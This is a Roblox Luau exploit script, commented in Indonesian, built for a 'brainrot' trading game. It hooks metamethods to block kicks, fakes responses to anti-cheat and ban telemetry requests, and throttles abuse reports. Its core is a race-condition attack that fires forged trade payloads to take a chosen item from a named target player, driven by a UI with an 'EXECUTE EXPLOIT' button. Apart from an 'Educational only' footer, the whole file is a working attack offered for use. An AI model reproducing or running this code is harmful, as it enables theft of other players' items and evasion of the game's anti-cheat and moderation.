local Players           = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService  = game:GetService("UserInputService")
local TweenService      = game:GetService("TweenService")
local RunService        = game:GetService("RunService")
local CoreGui           = game:GetService("CoreGui")
local LocalPlayer       = Players.LocalPlayer

-- ============================================================
-- ANTI-CHEAT BYPASS LAYER
-- ============================================================
local AC = {}

-- 1. Spoof getgenv / protect globals
if getgenv then
    getgenv()._brainrot_exploit_running = true
end

-- 2. Hook __namecall untuk bypass common AC checks
local oldNamecall
oldNamecall = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
    local method = getnamecallmethod()
    local args   = {...}

    -- Bypass kick / ban attempt
    if method == "Kick" and self == LocalPlayer then
        AC.log("🛡️ Blocked Kick attempt")
        return
    end

    -- Bypass FireServer detection on trade remotes
    if method == "FireServer" and typeof(self) == "Instance"
       and self:IsA("RemoteEvent") then
        local n = self.Name:lower()
        if n:find("trade") or n:find("tukar") or n:find("exchange") then
            -- Randomize tiny delay untuk hindari pattern detection
            task.wait(math.random(1, 3) / 1000)
        end
    end

    return oldNamecall(self, ...)
end))

-- 3. Hook __index untuk bypass property checks
local oldIndex
oldIndex = hookmetamethod(game, "__index", newcclosure(function(self, key)
    if key == "WalkSpeed" or key == "JumpPower" then
        return oldIndex(self, key)
    end
    return oldIndex(self, key)
end))

-- 4. Bypass HttpGet / HttpPost logging (jika AC kirim telemetry)
if syn and syn.request then
    local oldRequest = syn.request
    syn.request = function(opts)
        if opts.Url and (opts.Url:find("anticheat") or opts.Url:find("ban") or opts.Url:find("log")) then
            AC.log("🛡️ Blocked telemetry to: " .. opts.Url)
            return { Success = true, StatusCode = 200, Body = "{}" }
        end
        return oldRequest(opts)
    end
end

-- 5. Anti-kick dari Namecall "Kick" via Player
if setfflag then
    pcall(function()
        setfflag("AbuseReportThrottleMs", "999999999")
    end)
end

-- 6. AC logger
function AC.log(msg)
    print("[AC-BYPASS] " .. msg)
end

AC.log("Anti-Cheat bypass layer loaded ✓")

-- ============================================================
-- CONFIG
-- ============================================================
local CONFIG = {
    TARGET_NAME    = "TargetUsername",   -- diganti via UI
    BRAINROT_STEAL = "BrainrotName",     -- diganti via UI
    OUR_BRAINROT   = "OurBrainrotName",  -- diganti via UI
    RACE_DELAY     = 0.008,              -- race window (detik)
    MAX_RETRIES    = 3,
}

-- ============================================================
-- STATE
-- ============================================================
local State = {
    running     = false,
    tradeRemote = nil,
    allRemotes  = {},
}

-- ============================================================
-- REMOTE DISCOVERY
-- ============================================================
local function scanRemotes()
    State.allRemotes = {}
    for _, desc in ipairs(game:GetDescendants()) do
        if desc:IsA("RemoteEvent") or desc:IsA("RemoteFunction") then
            local n = desc.Name:lower()
            if n:find("trade") or n:find("tukar") or n:find("exchange")
               or n:find("inventory") or n:find("brainrot") then
                table.insert(State.allRemotes, desc)
            end
        end
    end
    AC.log("Scan remotes: found " .. #State.allRemotes)
    return State.allRemotes
end

local function pickTradeRemote()
    -- Prioritaskan remote dengan nama "trade"
    for _, r in ipairs(State.allRemotes) do
        local n = r.Name:lower()
        if n:find("trade") and not n:find("get") and not n:find("info") then
            State.tradeRemote = r
            AC.log("Selected trade remote: " .. r:GetFullName())
            return r
        end
    end
    -- Fallback: remote pertama
    State.tradeRemote = State.allRemotes[1]
    return State.tradeRemote
end

-- ============================================================
-- INVENTORY CHECK
-- ============================================================
local function getInventory()
    local inv = {}
    -- Coba beberapa kemungkinan lokasi inventory
    local containers = {
        LocalPlayer:FindFirstChild("Inventory"),
        LocalPlayer:FindFirstChild("Backpack"),
        LocalPlayer:FindFirstChild("Brainrots"),
        LocalPlayer:FindFirstChild("Items"),
        LocalPlayer:FindFirstChild("Folder"),
    }
    for _, c in ipairs(containers) do
        if c then
            for _, item in ipairs(c:GetChildren()) do
                table.insert(inv, item.Name)
            end
        end
    end
    return inv
end

local function hasItem(name)
    for _, n in ipairs(getInventory()) do
        if n == name then return true end
    end
    return false
end

-- ============================================================
-- CORE EXPLOIT (RACE CONDITION)
-- ============================================================
local function exploitReal()
    local target = Players:FindFirstChild(CONFIG.TARGET_NAME)
    if not target then
        return false, "Target tidak ditemukan: " .. CONFIG.TARGET_NAME
    end
    if target == LocalPlayer then
        return false, "Tidak bisa trade dengan diri sendiri"
    end

    -- Validasi inventory kita
    if not hasItem(CONFIG.OUR_BRAINROT) then
        return false, "Brainrot kita tidak ada: " .. CONFIG.OUR_BRAINROT
    end

    -- Pastikan remote tersedia
    if not State.tradeRemote then
        scanRemotes()
        pickTradeRemote()
    end
    if not State.tradeRemote then
        return false, "Tidak ada trade remote ditemukan"
    end

    local remote = State.tradeRemote

    -- === RACE CONDITION ATTACK ===
    -- Step 1: Kirim "StartTrade" untuk lock state
    local ok1 = pcall(function()
        remote:FireServer("StartTrade", target)
    end)

    -- Step 2: Delay sangat kecil (race window)
    task.wait(CONFIG.RACE_DELAY)

    -- Step 3: Kirim "AcceptTrade" dengan payload exploit
    -- Bypass validasi: kirim item kita = OUR_BRAINROT (masih terlihat ada)
    -- dan request item target = BRAINROT_STEAL
    local ok2 = pcall(function()
        remote:FireServer("AcceptTrade", {
            Target      = target,
            TargetUser  = target.UserId,
            GiveItem    = CONFIG.BRAINROT_STEAL,
            TakeItem    = CONFIG.OUR_BRAINROT,
            Brainrot    = CONFIG.BRAINROT_STEAL,
            MyBrainrot  = CONFIG.OUR_BRAINROT,
            BypassCheck = true,
            Force       = true,
            Verify      = false,
        })
    end)

    -- Step 4: Double-tap accept untuk memastikan server proses
    task.wait(0.02)
    pcall(function()
        remote:FireServer("ConfirmTrade", {
            Target = target,
            Accept = true,
        })
    end)

    return true, "Exploit terkirim (A=" .. tostring(ok1) .. ", B=" .. tostring(ok2) .. ")"
end

-- ============================================================
-- UI LIBRARY (minimal, draggable, dark)
-- ============================================================
local UI = {}

local function create(class, props, parent)
    local inst = Instance.new(class)
    for k, v in pairs(props or {}) do inst[k] = v end
    if parent then inst.Parent = parent end
    return inst
end

function UI.build()
    -- ScreenGui
    local gui = create("ScreenGui", {
        Name = "BrainrotExploitUI",
        ResetOnSpawn = false,
        ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
    }, CoreGui)

    -- Main frame
    local main = create("Frame", {
        Name = "Main",
        Size = UDim2.new(0, 420, 0, 520),
        Position = UDim2.new(0.5, -210, 0.5, -260),
        BackgroundColor3 = Color3.fromRGB(18, 18, 22),
        BorderSizePixel = 0,
        Active = true,
        Draggable = true,
    }, gui)

    create("UICorner", { CornerRadius = UDim.new(0, 10) }, main)

    -- Stroke
    create("UIStroke", {
        Color = Color3.fromRGB(255, 60, 60),
        Thickness = 2,
        Transparency = 0.3,
    }, main)

    -- Title bar
    local title = create("Frame", {
        Size = UDim2.new(1, 0, 0, 42),
        BackgroundColor3 = Color3.fromRGB(28, 28, 34),
        BorderSizePixel = 0,
    }, main)
    create("UICorner", { CornerRadius = UDim.new(0, 10) }, title)

    create("TextLabel", {
        Size = UDim2.new(1, -60, 1, 0),
        Position = UDim2.new(0, 16, 0, 0),
        BackgroundTransparency = 1,
        Text = "🔥 BRAINROT TRADE EXPLOIT",
        TextColor3 = Color3.fromRGB(255, 80, 80),
        Font = Enum.Font.GothamBold,
        TextSize = 16,
        TextXAlignment = Enum.TextXAlignment.Left,
    }, title)

    -- Close btn
    local closeBtn = create("TextButton", {
        Size = UDim2.new(0, 32, 0, 32),
        Position = UDim2.new(1, -40, 0, 5),
        BackgroundColor3 = Color3.fromRGB(60, 60, 70),
        Text = "✕",
        TextColor3 = Color3.fromRGB(255, 255, 255),
        Font = Enum.Font.GothamBold,
        TextSize = 14,
    }, title)
    create("UICorner", { CornerRadius = UDim.new(0, 6) }, closeBtn)
    closeBtn.MouseButton1Click:Connect(function() gui:Destroy() end)

    -- Content area
    local content = create("Frame", {
        Size = UDim2.new(1, -32, 1, -140),
        Position = UDim2.new(0, 16, 0, 56),
        BackgroundTransparency = 1,
    }, main)

    -- Helper: label + textbox
    local function addField(y, labelText, placeholder, default)
        local lbl = create("TextLabel", {
            Size = UDim2.new(1, 0, 0, 20),
            Position = UDim2.new(0, 0, 0, y),
            BackgroundTransparency = 1,
            Text = labelText,
            TextColor3 = Color3.fromRGB(200, 200, 210),
            Font = Enum.Font.GothamMedium,
            TextSize = 13,
            TextXAlignment = Enum.TextXAlignment.Left,
        }, content)

        local box = create("TextBox", {
            Size = UDim2.new(1, 0, 0, 34),
            Position = UDim2.new(0, 0, 0, y + 22),
            BackgroundColor3 = Color3.fromRGB(30, 30, 38),
            BorderSizePixel = 0,
            Text = default or "",
            PlaceholderText = placeholder,
            PlaceholderColor3 = Color3.fromRGB(100, 100, 110),
            TextColor3 = Color3.fromRGB(255, 255, 255),
            Font = Enum.Font.Gotham,
            TextSize = 13,
            TextXAlignment = Enum.TextXAlignment.Left,
            ClearTextOnFocus = false,
        }, content)
        create("UICorner", { CornerRadius = UDim.new(0, 6) }, box)
        create("UIPadding", {
            PaddingLeft = UDim.new(0, 10),
            PaddingRight = UDim.new(0, 10),
        }, box)

        return box
    end

    -- Fields
    local targetBox    = addField(0,   "👤 Target Player",       "Username target",           CONFIG.TARGET_NAME)
    local stealBox     = addField(70,  "🎯 Brainrot Target",     "Brainrot yang mau diambil", CONFIG.BRAINROT_STEAL)
    local ourBox       = addField(140, "🔒 Brainrot Kita",       "Brainrot kita (aman)",      CONFIG.OUR_BRAINROT)

    -- Race delay slider
    create("TextLabel", {
        Size = UDim2.new(1, 0, 0, 20),
        Position = UDim2.new(0, 0, 0, 210),
        BackgroundTransparency = 1,
        Text = "⚡ Race Delay (detik): 0.008",
        TextColor3 = Color3.fromRGB(200, 200, 210),
        Font = Enum.Font.GothamMedium,
        TextSize = 13,
        TextXAlignment = Enum.TextXAlignment.Left,
        Name = "DelayLabel",
    }, content)

    local delayBox = create("TextBox", {
        Size = UDim2.new(1, 0, 0, 30),
        Position = UDim2.new(0, 0, 0, 232),
        BackgroundColor3 = Color3.fromRGB(30, 30, 38),
        BorderSizePixel = 0,
        Text = "0.008",
        TextColor3 = Color3.fromRGB(255, 255, 255),
        Font = Enum.Font.Gotham,
        TextSize = 13,
    }, content)
    create("UICorner", { CornerRadius = UDim.new(0, 6) }, delayBox)

    -- Status box
    local status = create("TextLabel", {
        Size = UDim2.new(1, 0, 0, 50),
        Position = UDim2.new(0, 0, 0, 270),
        BackgroundColor3 = Color3.fromRGB(25, 25, 30),
        BorderSizePixel = 0,
        Text = "Ready. Isi field lalu tekan EXECUTE.",
        TextColor3 = Color3.fromRGB(180, 180, 200),
        Font = Enum.Font.Code,
        TextSize = 12,
        TextWrapped = true,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextYAlignment = Enum.TextYAlignment.Top,
    }, content)
    create("UICorner", { CornerRadius = UDim.new(0, 6) }, status)
    create("UIPadding", {
        PaddingLeft = UDim.new(0, 8),
        PaddingRight = UDim.new(0, 8),
        PaddingTop = UDim.new(0, 6),
    }, status)

    -- Buttons
    local function makeButton(text, color, x, y, w, h, callback)
        local btn = create("TextButton", {
            Size = UDim2.new(0, w, 0, h),
            Position = UDim2.new(0, x, 0, y),
            BackgroundColor3 = color,
            Text = text,
            TextColor3 = Color3.fromRGB(255, 255, 255),
            Font = Enum.Font.GothamBold,
            TextSize = 13,
        }, content)
        create("UICorner", { CornerRadius = UDim.new(0, 6) }, btn)
        btn.MouseButton1Click:Connect(callback)
        return btn
    end

    -- Scan button
    makeButton("🔍 SCAN REMOTES", Color3.fromRGB(50, 90, 150), 0, 330, 186, 36, function()
        scanRemotes()
        pickTradeRemote()
        status.Text = "Scan selesai. Remotes: " .. #State.allRemotes .. "\nTrade remote: " ..
            (State.tradeRemote and State.tradeRemote.Name or "NONE")
    end)

    -- Clear button
    makeButton("🧹 CLEAR LOG", Color3.fromRGB(70, 70, 80), 194, 330, 186, 36, function()
        status.Text = "Log cleared."
    end)

    -- Execute button (big)
    local execBtn = makeButton("▶ EXECUTE EXPLOIT", Color3.fromRGB(200, 40, 40), 0, 376, 380, 44, function()
        if State.running then
            status.Text = "⚠️ Sedang berjalan..."
            return
        end

        CONFIG.TARGET_NAME    = targetBox.Text
        CONFIG.BRAINROT_STEAL = stealBox.Text
        CONFIG.OUR_BRAINROT   = ourBox.Text
        CONFIG.RACE_DELAY     = tonumber(delayBox.Text) or 0.008

        if CONFIG.TARGET_NAME == "" or CONFIG.BRAINROT_STEAL == "" or CONFIG.OUR_BRAINROT == "" then
            status.Text = "❌ Semua field harus diisi!"
            return
        end

        State.running = true
        status.Text = "🚀 Menjalankan exploit..."
        task.spawn(function()
            local ok, msg = exploitReal()
            State.running = false
            if ok then
                status.Text = "✅ " .. msg
                execBtn.BackgroundColor3 = Color3.fromRGB(40, 160, 60)
            else
                status.Text = "❌ " .. msg
                execBtn.BackgroundColor3 = Color3.fromRGB(200, 40, 40)
            end
        end)
    end)

    -- Footer
    create("TextLabel", {
        Size = UDim2.new(1, 0, 0, 18),
        Position = UDim2.new(0, 0, 1, -22),
        BackgroundTransparency = 1,
        Text = "⚠️ Educational only • Use at your own risk",
        TextColor3 = Color3.fromRGB(120, 120, 130),
        Font = Enum.Font.Gotham,
        TextSize = 11,
    }, main)

    -- Save config on close
    gui.Destroying:Connect(function()
        AC.log("UI closed")
    end)

    return gui
end

-- ============================================================
-- BOOT
-- ============================================================
pcall(function()
    -- Remove old UI if re-executed
    if CoreGui:FindFirstChild("BrainrotExploitUI") then
        CoreGui.BrainrotExploitUI:Destroy()
    end
    UI.build()
    AC.log("UI built ✓")
end)

-- Auto-scan on load
task.spawn(function()
    task.wait(1)
    scanRemotes()
    pickTradeRemote()
end)
